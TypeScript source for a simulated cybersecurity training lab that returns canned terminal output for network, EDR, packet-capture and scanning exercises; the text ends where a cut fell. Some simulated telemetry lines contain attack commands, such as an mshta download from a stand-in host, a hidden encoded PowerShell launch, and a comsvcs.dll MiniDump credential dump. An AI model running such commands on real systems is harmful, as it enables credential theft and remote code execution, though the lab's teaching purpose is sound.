import type { LabEnvironmentKey, LabSession, LabTemplate } from '../../src/types/domain.ts';

export interface LabCommandResult {
  output: string[];
  clear?: boolean;
  executedAt: string;
}

export interface LabProvider {
  readonly mode: 'demo-simulated';
  getSession(userId: string, templateKey: LabEnvironmentKey): LabSession | null;
  listActiveSessions(): LabSession[];
  startSession(userId: string, template: LabTemplate, durationMinutes: number): LabSession;
  stopSession(userId: string, templateKey: LabEnvironmentKey): LabSession | null;
  resetSession(userId: string, template: LabTemplate, durationMinutes: number): LabSession;
  executeDemoCommand(
    userId: string,
    templateKey: LabEnvironmentKey,
    command: string,
  ): LabCommandResult;
}

const DEMO_NOTICE =
  'DEMONSTRATION LAB SIMULATION — Not connected to a live container, virtual machine, Cisco hardware, or external network.';

const ENV_BANNERS: Record<LabEnvironmentKey, string[]> = {
  terminal: [
    'Cybersecurity Labs Browser Terminal [Simulation Shell]',
    'Type `help` to inspect available synthetic diagnostic commands.',
  ],
  networking_firewall: [
    'Networking & Firewall Perimeter Lab [Simulated Host: fw-edge-01]',
    'Inspect synthetic UFW/iptables firewall rules, routing tables, and packet logs.',
  ],
  cisco_packet: [
    'Cisco Packet Network Lab [Simulated Cisco IOS: RTR-EDGE-01 / SW-CORE-01]',
    'Run `show vlan brief`, `show ip int brief`, `show access-lists`, `show ip route`, or `packet-trace`.',
  ],
  wireshark_pcap: [
    'Packet Capture & Wireshark Lab [Simulated PCAP Workbench]',
    'Run `capinfos capture.pcap`, `tshark -r capture.pcap`, `tshark dns`, `tshark http`, `tshark syn`, `tshark smb`, or `follow-tcp-stream 12`.',
  ],
  nmap_recon: [
    'Nmap Recon & Port Scanning Lab [Simulated Scanner Host: recon-01]',
    'Target lab subnet: 10.24.0.0/24. Run `nmap -sn 10.24.0.0/24`, `nmap -sV 10.24.0.25`, `nmap -sS 10.24.0.30`, `nmap -p- 10.24.0.30`, or `nmap -O 10.24.0.25`.',
  ],
  crowdstrike_edr: [
    'CrowdStrike Falcon EDR & RTR Lab [Simulated Falcon Host: EXEC-WIN11-04]',
    'Run `falcon-detections`, `falcon-ps`, `fql-query`, `rtr-connect`, or `falcon-contain`.',
  ],
  sophos_xdr: [
    'Sophos Central XDR & XG Firewall Lab [Simulated Host: SRV-ERP-03 / Sophos-XG-01]',
    'Run `sophos-heartbeat`, `cryptoguard-status`, `sophos-xg logs`, `sophos-atp events`, or `intercept-x isolate`.',
  ],
  nextgen_firewall: [
    'Next-Gen Firewall & Zero Trust Cloud Lab [Simulated Appliance: NGFW-PA-01]',
    'Run `ngfw-appid status`, `ngfw-tls decrypt-log`, `ztna-policy audit`, `cloud-iam check`, or `k8s-runtime alerts`.',
  ],
  malware_analysis: [
    'Malware Analysis & Reverse Triage Sandbox [Simulated REMnux Node: malware-box]',
    'Run `pe-headers`, `iat-inspect`, `strings-scan`, `yara-match`, `sandbox-run`, or `sha256-lookup`.',
  ],
  kali: [
    'Kali Linux Offensive Workbench [Simulated Container State]',
    'Target scope restricted to synthetic lab subnet 10.24.0.0/24. Type `help` for commands.',
  ],
  ubuntu: [
    'Ubuntu 24.04 Hardening Node [Simulated Host: app-fin-01]',
    'Inspect synthetic auth logs, systemd units, and permissions. Type `help` for commands.',
  ],
  windows: [
    'Windows PowerShell Endpoint Console [Simulated Host: FIN-WKSTN-08]',
    'Inspect synthetic Security Events and scheduled tasks. Type `help` for commands.',
  ],
  web_api: [
    'Web & API Security Lab [Simulated OWASP Test Sandbox]',
    'Run `curl -I https://portal.example`, `jwt-decode token.txt`, or `test-idor /api/users/2`.',
  ],
  soc: [
    'SOC SIEM & Telemetry Console [Simulated Analyst Node]',
    'Query synthetic alerts, proxy egress, and DNS events. Type `help` for commands.',
  ],
  forensics: [
    'Digital Forensics Workstation [Simulated DFIR Mount /evidence/ro]',
    'Inspect synthetic SHA-256 manifests and host timelines. Type `help` for commands.',
  ],
};

class DemoLabProvider implements LabProvider {
  readonly mode = 'demo-simulated' as const;
  private sessions = new Map<string, LabSession>();

  private keyFor(userId: string, templateKey: LabEnvironmentKey): string {
    return `${userId}:${templateKey}`;
  }

  getSession(userId: string, templateKey: LabEnvironmentKey): LabSession | null {
    const existing = this.sessions.get(this.keyFor(userId, templateKey));
    if (!existing) return null;
    if (existing.state === 'running' && existing.expiresAt) {
      const remaining = Math.max(
        0,
        Math.floor((new Date(existing.expiresAt).getTime() - Date.now()) / 1000),
      );
      existing.remainingSeconds = remaining;
      if (remaining === 0) {
        existing.state = 'stopped';
      }
    }
    return { ...existing };
  }

  listActiveSessions(): LabSession[] {
    const active: LabSession[] = [];
    for (const session of this.sessions.values()) {
      const refreshed = this.getSession(session.userId, session.templateKey);
      if (refreshed && refreshed.state === 'running') {
        active.push(refreshed);
      }
    }
    return active.sort((a, b) => {
      const ta = a.startedAt ? new Date(a.startedAt).getTime() : 0;
      const tb = b.startedAt ? new Date(b.startedAt).getTime() : 0;
      return tb - ta;
    });
  }

  startSession(userId: string, template: LabTemplate, durationMinutes: number): LabSession {
    const startedAt = new Date();
    const seconds = durationMinutes * 60;
    const expiresAt = new Date(startedAt.getTime() + seconds * 1000);
    const session: LabSession = {
      id: `sim-lab-${globalThis.crypto.randomUUID().slice(0, 8)}`,
      userId,
      templateKey: template.key,
      templateTitle: template.title,
      state: 'running',
      startedAt: startedAt.toISOString(),
      expiresAt: expiresAt.toISOString(),
      remainingSeconds: seconds,
      isSimulated: true,
      providerNotice: DEMO_NOTICE,
    };
    this.sessions.set(this.keyFor(userId, template.key), session);
    return { ...session };
  }

  stopSession(userId: string, templateKey: LabEnvironmentKey): LabSession | null {
    const key = this.keyFor(userId, templateKey);
    const existing = this.sessions.get(key);
    if (!existing) return null;
    const updated: LabSession = {
      ...existing,
      state: 'stopped',
      remainingSeconds: 0,
      expiresAt: new Date().toISOString(),
    };
    this.sessions.set(key, updated);
    return { ...updated };
  }

  resetSession(userId: string, template: LabTemplate, durationMinutes: number): LabSession {
    return this.startSession(userId, template, durationMinutes);
  }

  executeDemoCommand(
    userId: string,
    templateKey: LabEnvironmentKey,
    rawCommand: string,
  ): LabCommandResult {
    const executedAt = new Date().toISOString();
    const session = this.getSession(userId, templateKey);
    if (!session || session.state !== 'running') {
      return {
        executedAt,
        output: ['[Simulation Inactive] Click "Start Lab" before running commands.'],
      };
    }

    const cmd = rawCommand.trim();
    if (!cmd) {
      return { executedAt, output: [] };
    }

    const lower = cmd.toLowerCase();
    if (lower === 'clear') {
      return { executedAt, output: [], clear: true };
    }

    if (lower === 'help' || lower === '?') {
      if (templateKey === 'cisco_packet') {
        return {
          executedAt,
          output: [
            ...ENV_BANNERS[templateKey],
            'Supported Cisco IOS & Packet Network commands:',
            '  show ip int brief       Display router interface IP & link status',
            '  show vlan brief         Inspect switchport VLAN assignments (spot rogue VLANs)',
            '  show interfaces trunk   Check 802.1Q trunk links across switches',
            '  show access-lists       Audit Cisco ACL rules (permit/deny)',
            '  show ip route           Display static and connected routes',
            '  show running-config     View synthetic edge router/switch configuration',
            '  show mac address-table  Locate MAC addresses per switchport',
            '  packet-trace            Simulate packet forwarding path across VLANs & ACLs',
            '  ping 10.10.20.1         Test simulated reachability to Finance gateway',
            '  traceroute 10.50.4.19   Trace hop path through simulated routers',
            '  clear                   Clear console buffer',
          ],
        };
      }
      if (templateKey === 'networking_firewall') {
        return {
          executedAt,
          output: [
            ...ENV_BANNERS[templateKey],
            'Supported Networking & Firewall commands:',
            '  ufw status verbose      Inspect active firewall allow/deny policy',
            '  iptables -L -n -v       View packet counters & netfilter chains',
            '  cat firewall.log        Read synthetic perimeter DROP/ALLOW events',
            '  cat nat_rules.conf      Inspect NAT forwarding configuration',
            '  tcpdump -i eth0         Capture simulated live TCP/UDP packets',
            '  ss -tulnp               List listening ports and active sockets',
            '  ip route                Inspect Linux kernel routing table',
            '  traceroute 198.51.100.44  Trace outbound network hops',
            '  clear                   Clear terminal buffer',
          ],
        };
      }
      if (templateKey === 'wireshark_pcap') {
        return {
          executedAt,
          output: [
            ...ENV_BANNERS[templateKey],
            'Supported Packet Capture (Wireshark / tshark) commands:',
            '  capinfos capture.pcap      Display capture summary & packet counts',
            '  tshark -r capture.pcap     List captured packets with timestamps',
            '  tshark dns                 Filter DNS TXT queries (spot hex tunneling)',
            '  tshark http                Filter HTTP POST requests & C2 beacons',
            '  tshark syn                 Filter TCP SYN packets with ACK=0 (tcp.flags.syn==1 && tcp.flags.ack==0)',
            '  tshark smb                 Filter TCP 445 SMB2 lateral movement packets',
            '  tshark stats               Display IP endpoint conversation summary',
            '  follow-tcp-stream 12       Reassemble HTTP cleartext login stream #12',
            '  clear                      Clear terminal buffer',
          ],
        };
      }
      if (templateKey === 'nmap_recon') {
        return {
          executedAt,
          output: [
            ...ENV_BANNERS[templateKey],
            'Supported Nmap Reconnaissance & Port Scanning commands:',
            '  nmap -sn 10.24.0.0/24      Ping sweep to discover live hosts on lab subnet',
            '  nmap -sV 10.24.0.25        Probe open ports for exact service & version banners',
            '  nmap -sS 10.24.0.30        Stealth SYN scan showing open vs filtered ports',
            '  nmap -p- 10.24.0.30        Full 65,535-port scan to spot non-standard high ports',
            '  nmap -O 10.24.0.25         TCP/IP stack OS fingerprinting',
            '  nmap --script vuln 10.24.0.25  Run NSE vulnerability checks against Apache/MySQL',
            '  clear                      Clear terminal buffer',
          ],
        };
      }
      if (templateKey === 'crowdstrike_edr') {
        return {
          executedAt,
          output: [
            ...ENV_BANNERS[templateKey],
            'Supported CrowdStrike Falcon EDR & Real-Time Response commands:',
            '  falcon-detections       List active Falcon IOA/IOC endpoint detections',
            '  falcon-ps               Inspect Falcon parent-child process execution tree',
            '  fql-query               Run simulated Falcon Query Language (FQL) telemetry lookup',
            '  rtr-connect             Open simulated Real-Time Response shell to EXEC-WIN11-04',
            '  falcon-contain          Simulate host network containment via Falcon Sensor AID',
            '  falcon-ioc search       Search synthetic CrowdStrike Threat Graph hashes/domains',
            '  clear                   Clear console buffer',
          ],
        };
      }
      if (templateKey === 'sophos_xdr') {
        return {
          executedAt,
          output: [
            ...ENV_BANNERS[templateKey],
            'Supported Sophos Intercept X & XG Firewall commands:',
            '  sophos-heartbeat        Check Synchronized Security Heartbeat health (GREEN/RED)',
            '  cryptoguard-status      Inspect Intercept X behavioral anti-ransomware detections',
            '  sophos-xg logs          Review Sophos XG Firewall IPS & lateral block logs',
            '  sophos-atp events       View Sophos Active Threat Response (ATP) C2 detections',
            '  intercept-x isolate     Simulate automated/manual Sophos endpoint isolation',
            '  clear                   Clear console buffer',
          ],
        };
      }
      if (templateKey === 'nextgen_firewall') {
        return {
          executedAt,
          output: [
            ...ENV_BANNERS[templateKey],
            'Supported Next-Gen Firewall & Zero Trust commands:',
            '  ngfw-appid status       Inspect Layer-7 App-ID classification vs port 443 tunneling',
            '  ngfw-tls decrypt-log    View TLS decryption & SNI inspection anomalies',
            '  ztna-policy audit       Audit Zero Trust Network Access (ZTNA) session posture',
            '  cloud-iam check         Inspect unauthorized AWS/Cloud AssumeRole IAM telemetry',
            '  k8s-runtime alerts      Review Kubernetes container breakout & socket mount alerts',
            '  clear                   Clear console buffer',
          ],
        };
      }
      if (templateKey === 'malware_analysis') {
        return {
          executedAt,
          output: [
            ...ENV_BANNERS[templateKey],
            'Supported Static & Dynamic Malware Analysis commands:',
            '  pe-headers              Inspect PE section table, packer flags & section entropy',
            '  iat-inspect             Inspect Windows Import Address Table (injection APIs)',
            '  strings-scan            Extract suspicious ASCII/Unicode strings & mutex artifacts',
            '  yara-match              Run synthetic YARA signature scan on quarantined sample',
            '  sandbox-run             Detonate sample in isolated Phase 1 simulation sandbox',
            '  sha256-lookup           Check sample SHA-256 hash against Threat Intel feed',
            '  clear                   Clear console buffer',
          ],
        };
      }
      if (templateKey === 'web_api') {
        return {
          executedAt,
          output: [
            ...ENV_BANNERS[templateKey],
            'Supported Web & API Security commands:',
            '  curl -I https://portal.example  Inspect HTTP response security headers',
            '  jwt-decode token.txt            Decode synthetic JWT header & payload claims',
            '  test-idor /api/users/2          Check object-level authorization behavior',
            '  headers-check                   Audit CSP, HSTS, and cookie flags',
            '  clear                           Clear terminal buffer',
          ],
        };
      }
      return {
        executedAt,
        output: [
          ...ENV_BANNERS[templateKey],
          'Available simulation commands:',
          '  help           Show this command reference',
          '  whoami         Display simulated lab account context',
          '  ls             List synthetic workspace artifacts',
          '  cat <file>     Inspect synthetic log or manifest (e.g. cat alerts.log)',
          '  netstat        View simulated socket connections',
          '  nmap           Run simulated subnet port discovery (10.24.0.0/24)',
          '  ps             Inspect simulated running processes',
          '  sha256sum      Verify synthetic evidence manifest digest',
          '  clear          Clear terminal output buffer',
        ],
      };
    }

    // =========================================
    // CISCO PACKET NETWORK LAB COMMANDS
    // =========================================
    if (templateKey === 'cisco_packet') {
      if (lower.startsWith('show ip int') || lower === 'sh ip int br') {
        return {
          executedAt,
          output: [
            'RTR-EDGE-01# show ip interface brief',
            'Interface              IP-Address      OK? Method Status                Protocol',
            'GigabitEthernet0/0     10.10.0.1       YES manual up                    up',
            'GigabitEthernet0/1     10.50.0.1       YES manual administratively down   down',
            'GigabitEthernet0/2     198.51.100.1    YES manual up                    up',
            'Vlan10                 10.10.10.1      YES manual up                    up',
            'Vlan20                 10.10.20.1      YES manual up                    up',
          ],
        };
      }
      if (lower.startsWith('show vlan')) {
        return {
          executedAt,
          output: [
            'SW-CORE-01# show vlan brief',
            'VLAN Name                             Status    Ports',
            '---- -------------------------------- --------- -------------------------------',
            '1    default                          active    Gi0/1',
            '10   CORP_STAFF                       active    Gi0/3, Gi0/4',
            '20   FINANCE_LAN                      active    Gi0/5, Gi0/6',
            '40   ROGUE_TEMP_TRUNK                 active    Gi0/2',
            '99   GUEST_WIFI                       active    Gi0/7, Gi0/8',
          ],
        };
      }
      if (lower.includes('trunk')) {
        return {
          executedAt,
          output: [
            'SW-CORE-01# show interfaces trunk',
            'Port        Mode             Encapsulation  Status        Native vlan',
            'Gi0/1       on               802.1q         trunking      1',
            'Gi0/2       desirable        802.1q         trunking      40   <-- [AUDIT WARNING: Unexpected Trunk]',
          ],
        };
      }
      if (lower.startsWith('show access-lists') || lower.startsWith('show acl')) {
        return {
          executedAt,
          output: [
            'RTR-EDGE-01# show access-lists',
            'Extended IP access list 101',
            '    10 deny tcp any any eq 22 log (42 matches)',
            '    20 permit tcp any any eq 23 (18 matches)  <-- [VULNERABILITY: Telnet exposed]',
            '    30 permit tcp 10.10.20.0 0.0.0.255 any eq 443 (1204 matches)',
          ],
        };
      }
      if (lower.startsWith('show ip route')) {
        return {
          executedAt,
          output: [
            'RTR-DIST-02# show ip route',
            'Codes: C - connected, S - static, O - OSPF',
            'C    10.10.0.0/24 is directly connected, GigabitEthernet0/0',
            'C    10.10.20.0/24 is directly connected, Vlan20',
            'S    10.50.0.0/16 [1/0] via 172.16.99.2   <-- [WARNING: Misrouted static next-hop]',
          ],
        };
      }
      if (lower.startsWith('show run')) {
        return {
          executedAt,
          output: [
            '! Synthetic Cisco IOS Running Configuration',
            'hostname RTR-EDGE-01',
            'interface GigabitEthernet0/2',
            ' description Untrusted Branch Uplink',
            ' ip access-group 101 in',
            '!',
            'interface GigabitEthernet0/4',
            ' switchport mode access',
            ' switchport access vlan 20',
            '!',
            'ip route 10.50.0.0 255.255.0.0 172.16.99.2',
          ],
        };
      }
      if (lower.startsWith('show mac')) {
        return {
          executedAt,
          output: [
            'SW-CORE-01# show mac address-table',
            'Vlan    Mac Address       Type        Ports',
            '----    -----------       --------    -----',
            '  10    0050.56ab.1102    DYNAMIC     Gi0/3',
            '  20    0050.56ab.2209    DYNAMIC     Gi0/5',
            '  40    deed.beef.4040    DYNAMIC     Gi0/2',
          ],
        };
      }
      if (lower.startsWith('packet-trace')) {
        return {
          executedAt,
          output: [
            '[Packet Tracer Simulation] Tracing SRC=192.0.2.88 -> DST=10.10.1.1 PROTO=TCP DPT=23',
            '  Step 1: Ingress on RTR-EDGE-01 Gi0/2 (Zone: EXTERNAL)',
            '  Step 2: Evaluated Extended ACL 101 -> Matched Line 20 (permit tcp any any eq 23)',
            '  Step 3: Routed via Vlan10 -> SW-CORE-01 -> Delivered to host 10.10.1.1 [ALERT: Unencrypted Telnet Allowed]',
          ],
        };
      }
      if (lower.startsWith('ping')) {
        return {
          executedAt,
          output: [
            'Type escape sequence to abort.',
            'Sending 5, 100-byte ICMP Echos to target, timeout is 2 seconds:',
            '!!!!!',
            'Success rate is 100 percent (5/5), round-trip min/avg/max = 1/2/4 ms [Simulated]',
          ],
        };
      }
      if (lower.startsWith('traceroute')) {
        return {
          executedAt,
          output: [
            'Tracing the route in simulated Cisco topology:',
            '  1 10.10.0.1 (RTR-EDGE-01) 1 msec 1 msec',
            '  2 172.16.99.2 (Unexpected Next-Hop) 4 msec  <-- [Routing anomaly]',
          ],
        };
      }
    }

    // =========================================
    // NETWORKING & FIREWALL LAB COMMANDS
    // =========================================
    if (templateKey === 'networking_firewall') {
      if (lower.startsWith('ufw')) {
        return {
          executedAt,
          output: [
            'Status: active',
            'Logging: on (low)',
            'Default: deny (incoming), allow (outgoing), disabled (routed)',
            '',
            'To                         Action      From',
            '--                         ------      ----',
            '22/tcp                     DENY IN     192.0.2.88',
            '23/tcp                     ALLOW IN    Anywhere    # Legacy Rule [REVIEW]',
            '443/tcp                    ALLOW IN    10.10.20.0/24',
            '53/udp (OUT)               ALLOW OUT   10.50.4.19 -> 198.51.100.99  # Shadow DNS',
          ],
        };
      }
      if (lower.startsWith('iptables')) {
        return {
          executedAt,
          output: [
            'Chain INPUT (policy DROP 142 packets, 8520 bytes)',
            ' pkts bytes target     prot opt in     out     source               destination',
            '   42  2520 DROP       tcp  --  eth0   *       192.0.2.88           0.0.0.0/0            tcp dpt:22',
            '   18  1080 ACCEPT     tcp  --  eth0   *       0.0.0.0/0            0.0.0.0/0            tcp dpt:23',
            ' 1204 72240 ACCEPT     tcp  --  eth0   *       10.10.20.0/24        0.0.0.0/0            tcp dpt:443',
          ],
        };
      }
      if (lower.startsWith('tcpdump')) {
        return {
          executedAt,
          output: [
            'tcpdump: listening on eth0 (Simulated Interface)',
            '08:09:10.112 IP 10.50.4.19.51240 > 10.10.0.10.53: UDP, length 38 (Internal DNS)',
            '08:09:14.405 IP 10.50.4.19.51244 > 198.51.100.99.53: UDP, length 84 [ALERT: External DNS Egress]',
            '10:18:22.004 IP 192.0.2.88.49813 > 10.10.1.1.23: Flags [S], seq 99124, win 64240 [ALERT: Telnet SYN]',
          ],
        };
      }
      if (lower.startsWith('ip route')) {
        return {
          executedAt,
          output: [
            'default via 198.51.100.1 dev eth0 proto static',
            '10.10.0.0/24 dev eth1 proto kernel scope link src 10.10.0.1',
            '10.50.0.0/16 via 172.16.99.2 dev eth1   # [Misconfigured static route]',
          ],
        };
      }
      if (lower.startsWith('traceroute')) {
        return {
          executedAt,
          output: [
            'traceroute to 198.51.100.44 (198.51.100.44), 30 hops max [Simulated]',
            ' 1  fw-edge-01 (10.10.0.1)  0.842 ms',
            ' 2  isp-peering-sim (198.51.100.1)  4.112 ms',
            ' 3  198.51.100.44  12.601 ms',
          ],
        };
      }
    }

    // =========================================
    // WIRESHARK / PCAP LAB COMMANDS
    // =========================================
    if (templateKey === 'wireshark_pcap') {
      if (lower.startsWith('capinfos')) {
        return {
          executedAt,
          output: [
            'File name:           capture.pcap [SYNTHETIC]',
            'Number of packets:   1,842',
            'Capture duration:    300.4 seconds',
            'Protocols observed:  ETH:IP:UDP:DNS, ETH:IP:TCP:HTTP, ETH:IP:TCP:SMB2',
          ],
        };
      }
      if (lower.includes('syn') || lower.includes('tcp.flags')) {
        return {
          executedAt,
          output: [
            'Display Filter: tcp.flags.syn==1 && tcp.flags.ack==0',
            'No. Time     Source         Destination    Protocol Info',
            '201 18.002   198.51.100.74  10.24.18.10    TCP      54102 -> 21   [SYN] Seq=0 Win=1024',
            '202 18.003   198.51.100.74  10.24.18.10    TCP      54103 -> 22   [SYN] Seq=0 Win=1024',
            '203 18.004   198.51.100.74  10.24.18.10    TCP      54104 -> 80   [SYN] Seq=0 Win=1024',
            '204 18.005   198.51.100.74  10.24.18.10    TCP      54105 -> 443  [SYN] Seq=0 Win=1024',
            '205 18.006   198.51.100.74  10.24.18.10    TCP      54106 -> 3306 [SYN] Seq=0 Win=1024',
            '206 18.007   198.51.100.74  10.24.18.10    TCP      54107 -> 3389 [SYN] Seq=0 Win=1024',
          ],
        };
      }
      if (lower.startsWith('follow-tcp-stream') || lower.includes('stream 12')) {
        return {
          executedAt,
          output: [
            '=== Wireshark Follow TCP Stream (tcp.stream eq 12) [SYNTHETIC] ===',
            'POST /admin/login HTTP/1.1',
            'Host: legacy-portal.cyberlabs.local',
            'Content-Type: application/x-www-form-urlencoded',
            'User-Agent: Mozilla/5.0 (Windows NT 10.0)',
            '',
            'username=svc_portal&password=[REDACTED_CLEARTEXT_DEMO]&remember=1',
            'HTTP/1.1 302 Found | Set-Cookie: SESSION_ID=demo_session_991a',
          ],
        };
      }
      if (lower.includes('stats') || lower.includes('endpoints')) {
        return {
          executedAt,
          output: [
            'IPv4 Conversations & Endpoints [capture.pcap — SYNTHETIC]:',
            '10.24.18.55    <-> 10.10.0.10       482 packets   (DNS TXT / HTTP)',
            '198.51.100.74  <-> 10.24.18.10      612 packets   (Inbound SYN Port Scan)',
            '10.10.4.15     <-> 10.10.8.20       214 packets   (SMB2 ADMIN$ Lateral Move)',
          ],
        };
      }
      if (lower.includes('dns')) {
        return {
          executedAt,
          output: [
            'Display Filter: dns',
            'No. Time     Source       Destination    Protocol Info',
            ' 14 0.412    10.24.18.42  10.10.0.10     DNS      Standard query TXT 74676d73632d646e732d3031.telemetry-sync.example',
            ' 29 1.904    10.24.18.55  10.10.0.10     DNS      Standard query TXT 657866696c2d70636170.covert-c2.example',
          ],
        };
      }
      if (lower.includes('http')) {
        return {
          executedAt,
          output: [
            'Display Filter: http.request',
            'No. Time     Source       Destination    Protocol Info',
            ' 54 6.118    10.24.18.55  10.10.2.15     HTTP     POST /admin/login HTTP/1.1 (application/x-www-form-urlencoded) [Stream 12]',
            ' 88 12.001   10.24.18.42  198.51.100.44  HTTP     POST /metrics HTTP/1.1 (Host: cdn-metrics-edge.example)',
          ],
        };
      }
      if (lower.includes('smb')) {
        return {
          executedAt,
          output: [
            'Display Filter: smb2 || tcp.dstport==445',
            'No. Time     Source       Destination    Protocol Info',
            '412 45.210   10.10.4.15   10.10.8.20     SMB2     Tree Connect Request Tree: \\\\FS-FIN-02\\ADMIN$',
            '415 45.228   10.10.4.15   10.10.8.20     DCERPC   CreateServiceW (WinDefendSvcAux)',
          ],
        };
      }
      if (lower.startsWith('tshark')) {
        return {
          executedAt,
          output: [
            ' 14 0.412  10.24.18.42   -> 10.10.0.10     DNS   TXT 74676d73632d646e732d3031.telemetry-sync.example',
            ' 29 1.904  10.24.18.55   -> 10.10.0.10     DNS   TXT 657866696c2d70636170.covert-c2.example',
            ' 54 6.118  10.24.18.55   -> 10.10.2.15     HTTP  POST /admin/login [Stream 12]',
            '201 18.002 198.51.100.74 -> 10.24.18.10    TCP   [SYN] Scan burst (ports 21-3389)',
            '412 45.210 10.10.4.15    -> 10.10.8.20     SMB2  Tree Connect \\\\FS-FIN-02\\ADMIN$',
          ],
        };
      }
    }

    // =========================================
    // NMAP RECON & PORT SCANNING LAB COMMANDS
    // =========================================
    if (templateKey === 'nmap_recon') {
      if (lower.includes('-sn')) {
        return {
          executedAt,
          output: [
            'Starting Nmap 7.95 (Simulated Lab Scanner) — Host Discovery (-sn)',
            'Nmap scan report for gateway.lab (10.24.0.1)    Host is up (0.0012s latency).',
            'Nmap scan report for app-db-01.lab (10.24.0.25) Host is up (0.0024s latency).',
            'Nmap scan report for bastion-02.lab (10.24.0.30) Host is up (0.0031s latency).',
            'Nmap done: 256 IP addresses (3 hosts up) scanned in 1.42 seconds [Simulated]',
          ],
        };
      }
      if (lower.includes('--script') || lower.includes('vuln')) {
        return {
          executedAt,
          output: [
            'Nmap NSE Vulnerability Scan (10.24.0.25) [SIMULATED]',
            'PORT     STATE SERVICE VERSION',
            '8080/tcp open  http    Apache httpd 2.4.49',
            '| http-vuln-cve2021-41773:',
            '|   VULNERABLE: Apache HTTP Server 2.4.49 Path Traversal & RCE',
            '3306/tcp open  mysql   MySQL 5.7.38 (External bind 0.0.0.0 detected)',
          ],
        };
      }
      if (lower.includes('-o')) {
        return {
          executedAt,
          output: [
            'Nmap OS Detection (-O) for 10.24.0.25 [SIMULATED]',
            'Device type: general purpose',
            'Running: Linux 5.X',
            'OS details: Ubuntu 22.04 LTS (Linux 5.15) — Accuracy 97%',
          ],
        };
      }
      if (lower.includes('-p-')) {
        return {
          executedAt,
          output: [
            'Nmap Full 65,535-Port Scan (-p-) against 10.24.0.30 [SIMULATED]',
            'Not shown: 65532 filtered tcp ports (no-response)',
            'PORT     STATE    SERVICE  VERSION',
            '22/tcp   filtered ssh',
            '443/tcp  open     https    nginx 1.24.0',
            '9001/tcp open     ssh      OpenSSH 8.9p1 (Non-standard high management port)',
          ],
        };
      }
      if (lower.includes('-ss')) {
        return {
          executedAt,
          output: [
            'Nmap Stealth SYN Scan (-sS) against 10.24.0.30 [SIMULATED]',
            'PORT     STATE    SERVICE',
            '22/tcp   filtered ssh        <-- (Firewall drops SYN without RST)',
            '80/tcp   closed   http       <-- (Host replied with RST-ACK)',
            '443/tcp  open     https      <-- (Host replied with SYN-ACK)',
          ],
        };
      }
      if (lower.includes('-sv') || lower.startsWith('nmap')) {
        return {
          executedAt,
          output: [
            'Nmap Service & Version Detection (-sV) for app-db-01.lab (10.24.0.25) [SIMULATED]',
            'PORT     STATE SERVICE VERSION',
            '22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu',
            '3306/tcp open  mysql   MySQL 5.7.38 (Exposed to subnet)',
            '8080/tcp open  http    Apache httpd 2.4.49 ((Unix))',
            'Service detection performed. 1 simulated host scanned.',
          ],
        };
      }
    }

    // =========================================
    // CROWDSTRIKE FALCON EDR LAB COMMANDS
    // =========================================
    if (templateKey === 'crowdstrike_edr') {
      if (lower.startsWith('falcon-detections') || lower === 'detections') {
        return {
          executedAt,
          output: [
            'CrowdStrike Falcon Detections [SIMULATED SENSOR TELEMETRY]',
            'ID         Severity  Host           AID                 IOA Tactic / Technique',
            '---------- --------  -------------  ------------------  -----------------------------------------',
            'ldt:99041  HIGH      EXEC-WIN11-04  cs-aid-7841-99a0    Credential Access: T1003.001 (comsvcs.dll MiniDump)',
            'ldt:99038  MEDIUM    EXEC-WIN11-04  cs-aid-7841-99a0    Execution: T1218.005 (mshta.exe -> powershell.exe)',
          ],
        };
      }
      if (lower.startsWith('falcon-ps') || lower.startsWith('process-tree')) {
        return {
          executedAt,
          output: [
            'Falcon Process Rollup2 Tree — Host: EXEC-WIN11-04 (10.24.30.18)',
            '├─ PID 2180  winword.exe (user: cfo.exec)',
            '│  └─ PID 4412  mshta.exe https://sync-cloud-cdn.example/bootstrap.hta',
            '│     └─ PID 5190  powershell.exe -NoP -W Hidden -Enc ZQBjAGgAbw...',
            '│        └─ PID 7724  rundll32.exe C:\\Windows\\System32\\comsvcs.dll,MiniDump 612 C:\\PerfLogs\\mem.dmp full  <-- [BLOCKED BY IOA]',
          ],
        };
      }
      if (lower.startsWith('fql-query')) {
        return {
          executedAt,
          output: [
            'FQL Search: event_simpleName=NetworkConnectIP4 aid="cs-aid-7841-99a0"',
            '2026-12-03T14:21:08Z  LocalIP=10.24.30.18  RemoteIP=198.51.100.77  RemotePort=443  Domain=sync-cloud-cdn.example  App=powershell.exe',
            '2026-12-03T14:22:10Z  LocalIP=10.24.30.18  RemoteIP=198.51.100.77  RemotePort=443  Domain=sync-cloud-cdn.example  App=powershell.exe',
          ],
        };
      }
      if (lower.startsWith('rtr-connect')) {
        return {
          executedAt,
          output: [
            '[Falcon Real-Time Response (Simulated)] Connected to EXEC-WIN11-04 (AID: cs-aid-7841-99a0)',
            'RTR C:\\> Sensor Status: Online | Prevention Policy: Phase1-Strict | Active Handles: mem.dmp (Quarantined)',
          ],
        };
      }
      if (lower.startsWith('falcon-contain') || lower.startsWith('contain-host')) {
        return {
          executedAt,
          output: [
            '[SIMULATED CONTAINMENT] Network Containment requested for AID=cs-aid-7841-99a0 (EXEC-WIN11-04).',
            'Status: CONTAINED — Host isolated from corporate VLAN; only CrowdStrike Falcon cloud channel allowed.',
          ],
        };
      }
      if (lower.startsWith('falcon-ioc') || lower.startsWith('ioc-search')) {
        return {
          executedAt,
          output: [
            'CrowdStrike Threat Graph Lookup [SYNTHETIC]:',
            '  Domain: sync-cloud-cdn.example  | Verdict: Malicious (Loader C2) | First Seen: 2026-12-01',
            '  IP:     198.51.100.77           | Verdict: C2 Relay             | Active Hosts: 1 (EXEC-WIN11-04)',
          ],
        };
      }
    }

    // =========================================
    // SOPHOS INTERCEPT X & XG FIREWALL COMMANDS
    // =========================================
    if (templateKey === 'sophos_xdr') {
      if (lower.startsWith('sophos-heartbeat') || lower === 'heartbeat') {
        return {
          executedAt,
          output: [
            'Sophos Synchronized Security Heartbeat [Sophos-XG-01 <-> Endpoints]',
            'Hostname       IP Address    Agent              Heartbeat   Active Alert',
            '-------------  ------------  -----------------  ----------  --------------------------------------',
            'SRV-APP-01     10.30.12.10   Intercept X 2026   GREEN       None',
            'SRV-ERP-03     10.30.12.25   Intercept X 2026   RED         CryptoGuard-HMA-09 (Ransomware Suspect)',
            'WKSTN-ACC-12   10.30.14.40   Intercept X 2026   GREEN       None',
          ],
        };
      }
      if (lower.startsWith('cryptoguard')) {
        return {
          executedAt,
          output: [
            'Sophos Intercept X CryptoGuard Telemetry [SIMULATED]',
